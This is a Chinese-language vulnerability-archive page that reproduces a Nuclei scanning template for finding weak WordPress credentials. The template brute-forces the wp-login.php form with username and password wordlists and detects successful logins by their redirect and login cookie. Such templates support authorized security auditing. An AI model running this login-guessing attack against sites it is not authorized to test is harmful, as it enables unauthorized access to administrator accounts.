---
title: 'wordpress-weak-credentials: WordPress - Weak Credentials'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: wordpress
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/fuzzing/wordpress-weak-credentials.yaml
biupoc_url: https://poc.biu.life/ti/Yw4bU2eXVyIgpe9EE8NikiRIwt6yQZ2CkgPfp53CAN-VonzEbSF-7Xl_OVYgvYPWaYkyfksHDATTgbkb9YQ5_RnH0g
references:
- https://cloud.projectdiscovery.io/public/wordpress-weak-credentials
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/fuzzing/wordpress-weak-credentials.yaml
- https://github.com/orgs/projectdiscovery/discussions/3459
- https://www.reddit.com/r/Wordpress/comments/1r4gml2/client_needs_weak_passwords/
- https://wordpress.stackexchange.com/questions/408470/allow-weak-passwords
- https://www.acunetix.com/vulnerabilities/web/wordpress-weak-password-recovery-mechanism-for-forgotten-password-vulnerability-cve-2020-11027/
- https://hackertarget.com/attacking-wordpress/
- https://blog.tigertech.net/posts/blocking-weak-wordpress-passwords/
- https://www.invicti.com/web-application-vulnerabilities/weak-wordpress-security-key
---

# wordpress-weak-credentials: WordPress - Weak Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Yw4bU2eXVyIgpe9EE8NikiRIwt6yQZ2CkgPfp53CAN-VonzEbSF-7Xl_OVYgvYPWaYkyfksHDATTgbkb9YQ5_RnH0g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wordpress
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Weak WordPress Credentials were discovered.

## PoC

```yaml
id: wordpress-weak-credentials

info:
  name: WordPress - Weak Credentials
  author: evolutionsec
  severity: critical
  description: |
    Weak WordPress Credentials were discovered.
  reference:
    - https://www.wpwhitesecurity.com/strong-wordpress-passwords-wpscan/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N
    cvss-score: 9.3
    cwe-id: CWE-1391
  metadata:
    max-request: 276
  tags: wordpress,default-login,fuzz,fuzzing,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{BaseURL}}

        log={{users}}&pwd={{passwords}}

    attack: clusterbomb
    payloads:
      users: helpers/wordlists/wp-users.txt
      passwords: helpers/wordlists/wp-passwords.txt
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - '/wp-admin'
          - 'wordpress_logged_in'
        condition: and

      - type: status
        status:
          - 302
# digest: 4b0a00483046022100bec1c60f8371f4dea53355507f7fa11f40b4c9afba0227b54fdbaa7f0c1b45fb022100925cf7bba880dccfbe34f24aea418961b5446546911ed5b7fc3dcd8850e41f8f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wordpress-weak-credentials-wordpress-weak-credentials.yaml`](../../pocs/2025/2025_wordpress-weak-credentials-wordpress-weak-credentials.yaml)


## 参考链接

- https://cloud.projectdiscovery.io/public/wordpress-weak-credentials
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/fuzzing/wordpress-weak-credentials.yaml
- https://github.com/orgs/projectdiscovery/discussions/3459
- https://www.reddit.com/r/Wordpress/comments/1r4gml2/client_needs_weak_passwords/
- https://wordpress.stackexchange.com/questions/408470/allow-weak-passwords
- https://www.acunetix.com/vulnerabilities/web/wordpress-weak-password-recovery-mechanism-for-forgotten-password-vulnerability-cve-2020-11027/
- https://hackertarget.com/attacking-wordpress/
- https://blog.tigertech.net/posts/blocking-weak-wordpress-passwords/
- https://www.invicti.com/web-application-vulnerabilities/weak-wordpress-security-key
